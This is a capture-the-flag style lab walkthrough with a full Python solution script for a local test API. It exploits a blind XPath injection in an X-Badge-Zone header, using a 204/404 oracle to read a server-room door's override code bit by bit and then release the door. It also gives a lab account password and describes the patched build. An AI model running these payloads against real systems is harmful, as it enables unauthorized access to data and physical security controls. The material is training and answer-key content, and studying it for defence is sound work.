# REST-VH-01 · Badge sync: one bit behind a header

**Goal:** release the Manchester server-room door (MAN-SR-1) with its per-reset override code.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** REST, `http://127.0.0.1:8780/api/v2`.

1. Get an API token for jordan.reyes:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Read the OpenAPI document (`GET /api/v2/openapi.json`). Under the Facilities tag there are three routes:
   `GET /facilities/sites/{site}/doors`, `GET /facilities/sites/{site}/badges/{badge}` (the door
   controllers' badge check, with an optional **`X-Badge-Zone` header**) and
   `POST /facilities/doors/{door}/override` (the facilities desk, with the door's override code).
3. List the Manchester doors:

   ```http
   GET /api/v2/facilities/sites/MAN/doors HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" http://127.0.0.1:8780/api/v2/facilities/sites/MAN/doors
   ```

   `MAN-SR-1`, "Server room, level 2", is in zone `SR`. The list holds no codes.
4. Use the badge check as a controller does. A malformed badge gets `400` and the format with an example
   ("Badge numbers look like B-71104"); an unknown site gets `404`. With B-71104 and the zone `GEN` the answer is
   `204 No Content`; with the zone `SR` it is `404` (`{"error": {"code": "not_found", ...}}`):

   ```http
   GET /api/v2/facilities/sites/MAN/badges/B-71104 HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   X-Badge-Zone: SR
   ```

   ```bash
   curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $TOKEN" -H 'X-Badge-Zone: GEN' http://127.0.0.1:8780/api/v2/facilities/sites/MAN/badges/B-71104
   curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $TOKEN" -H 'X-Badge-Zone: SR' http://127.0.0.1:8780/api/v2/facilities/sites/MAN/badges/B-71104
   ```

5. Probe the inputs. `site` and `badge` take nothing but their formats. The zone takes anything: `GEN'` gives
   `404`, exactly like a badge without access. The broken filter is not reported; this is the **weak oracle**:
   204 or 404, nothing else. The zone is part of the filter
   `/directory/employee[@status='active' and location/@site='MAN' and access/@badge='B-71104' and access/zone/@ref='{zone}']`,
   so a zone of `x' or (CONDITION) or 'a'='b` makes the predicate `(… and zone='x') or CONDITION or false`:

   ```http
   GET /api/v2/facilities/sites/MAN/badges/B-71104 HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   X-Badge-Zone: x' or (1=1) or 'a'='b
   ```

   ```bash
   curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $TOKEN" -H "X-Badge-Zone: x' or (1=1) or 'a'='b" http://127.0.0.1:8780/api/v2/facilities/sites/MAN/badges/B-71104
   curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $TOKEN" -H "X-Badge-Zone: x' or (1=2) or 'a'='b" http://127.0.0.1:8780/api/v2/facilities/sites/MAN/badges/B-71104
   ```

   `1=1` gives `204`, `1=2` gives `404`: one bit per request, for any XPath condition.
6. Map the door. `count(//door[@id='MAN-SR-1'])=1` is true, so the doors are in the same document. `count(//door[@id='MAN-SR-1']/@*)<=4` is true
   and `<=3` false: four attributes. Read each name with the same bit, first its length
   (`string-length(name(//door[@id='MAN-SR-1']/@*[4]))=13`), then each character, halving a set of letters each time:
   `contains('abcdefghijklm',substring(name(//door[@id='MAN-SR-1']/@*[4]),1,1))`. The names are `id`, `zone`, `name` and
   **`override-code`**.
7. Read the code: `string-length(//door[@id='MAN-SR-1']/@override-code)=8` is true. For each position n, halve `A–Z0–9` with
   `contains('ABCDEFGHIJKLMNOPQR',substring(//door[@id='MAN-SR-1']/@override-code,n,1))`, then the half that holds it, and so on: about six
   requests a character, under 200 requests for the whole lab.
8. Release the door with the code:

   ```http
   POST /api/v2/facilities/doors/MAN-SR-1/override HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"code": "<override code>"}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data '{"code": "<override code>"}' http://127.0.0.1:8780/api/v2/facilities/doors/MAN-SR-1/override
   ```

   `{"door": "MAN-SR-1", "name": "Server room, level 2", "status": "released", "relock_seconds": 10}`. The lab is
   solved.
9. The patched build accepts only zone codes (2 to 4 capital letters) and binds `$zone`: every payload above gets
   `400 invalid_zone`, and the override code stays out of reach (10 tries per 5 minutes).

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""REST-VH-01 reference solution: badge sync, one bit behind a header.

1. Sign in to the Workplace API (POST /api/auth/token) as jordan.reyes.
2. Read /api/v2/openapi.json: the door controllers' badge check takes an optional X-Badge-Zone header, and the
   facilities desk can release a door with its override code.
3. List the doors of the Manchester site and pick the server room.
4. The badge check answers 204 (the badge opens doors in the zone) or 404 (anything else, errors included). The site
   and the badge number are validated; the zone header is not: x' or (CONDITION) or 'a'='b answers 204 exactly when
   CONDITION is true. That is the only signal.
5. With that one bit, find the server-room door's attribute that holds its code, then the code's length and each
   character (bisecting the character set with contains()).
6. POST the code to /api/v2/facilities/doors/{door}/override.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-VH-01"
USERNAME = "jordan.reyes"
SITE = "MAN"
ANY_BADGE = "B-00000"                 # any well-formed badge number: the condition decides the answer
NAME_CHARS = "abcdefghijklmnopqrstuvwxyz-"
CODE_CHARS = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0

    def call(self, method, path, body=None, content_type=None, headers=None):
        sent = {"Accept": "application/json", **(headers or {})}
        if self.token:
            sent["Authorization"] = f"Bearer {self.token}"
        if content_type:
            sent["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=sent)
        self.requests += 1
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def json(self, method, path, body=None, content_type=None, headers=None):
        status, text = self.call(method, path, body, content_type, headers)
        try:
            return status, json.loads(text) if text else {}
        except ValueError:
            return status, {}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)

    api = Client(args.url)
    status, text = api.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{args.password}</password>"
                            "</tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"sign-in failed (HTTP {status})")
    api.token = token.group(1)
    log(f"signed in as {USERNAME}")

    # Way in: the OpenAPI document lists the badge check, its zone header and the override.
    status, spec = api.json("GET", "/api/v2/openapi.json")
    paths = spec.get("paths") or {}
    check = next((p for p in paths if p.startswith("/facilities/") and "/badges/" in p), None)
    override = next((p for p in paths if p.startswith("/facilities/doors/") and p.endswith("/override")), None)
    doors_path = next((p for p in paths if p.startswith("/facilities/") and p.endswith("/doors")), None)
    if not (check and override and doors_path):
        finish(False, reason="the facilities routes are not in the OpenAPI document")
    header = next((prm["name"] for prm in paths[check]["get"].get("parameters") or [] if prm.get("in") == "header"),
                  None)
    log(f"badge check {check} with header {header}; override {override}")

    status, listing = api.json("GET", "/api/v2" + doors_path.replace("{site}", SITE))
    door = next((d for d in listing.get("doors") or [] if d.get("zone") == "SR"), None)
    if status != 200 or not door:
        finish(False, reason=f"no server-room door listed for {SITE} (HTTP {status})")
    log(f"target door {door['id']} ({door['name']}, zone {door['zone']})")
    check_url = "/api/v2" + check.replace("{site}", SITE).replace("{badge}", urllib.parse.quote(ANY_BADGE))

    def answer(zone):
        status, _ = api.call("GET", check_url, headers={header: zone})
        return status

    # The oracle: 204 or 404, nothing else. A broken filter looks exactly like "no access".
    broken = answer("GEN'")
    log(f"zone GEN: HTTP {answer('GEN')}; zone SR: HTTP {answer('SR')}; zone GEN' (broken): HTTP {broken}")

    def bit(condition):
        return answer(f"x' or ({condition}) or 'a'='b") == 204

    if not bit("1=1") or bit("1=2"):
        probe = answer("x' or (1=1) or 'a'='b")
        finish(False, reason=f"the zone header does not change the answer (a true condition gives HTTP {probe})")
    log("the zone header is evaluated: true conditions open, false ones do not")

    def number(expr, high=64):
        lo, hi = 0, high                     # value in [lo, hi]
        while lo < hi:
            mid = (lo + hi) // 2
            if bit(f"{expr} <= {mid}"):
                hi = mid
            else:
                lo = mid + 1
        return lo

    def text(expr, alphabet):
        out = ""
        for i in range(1, number(f"string-length({expr})") + 1):
            chars = alphabet
            while len(chars) > 1:
                half = chars[:len(chars) // 2]
                chars = half if bit(f"contains('{half}',substring({expr},{i},1))") else chars[len(half):]
            out += chars
        return out

    node = f"//door[@id='{door['id']}']"
    if not bit(f"count({node})=1"):
        finish(False, reason=f"no door element with id {door['id']}")
    names = [text(f"name({node}/@*[{k}])", NAME_CHARS) for k in range(1, number(f"count({node}/@*)", 16) + 1)]
    log(f"attributes of {door['id']}: {names}")
    attribute = next((n for n in names if "code" in n), None)
    if not attribute:
        finish(False, reason="no code attribute on the door")
    code = text(f"{node}/@{attribute}", CODE_CHARS)
    log(f"{attribute} = {code} ({api.requests} requests so far)")

    status, reply = api.json("POST", "/api/v2" + override.replace("{door}", door["id"]), json.dumps({"code": code}),
                             "application/json")
    if status != 200 or reply.get("status") != "released":
        finish(False, reason=f"the override was refused (HTTP {status})")
    log(f"{door['id']} released for {reply.get('relock_seconds')} seconds")
    finish(True, door=door["id"], override_code=code, status=reply.get("status"), requests=api.requests)


if __name__ == "__main__":
    main()
```
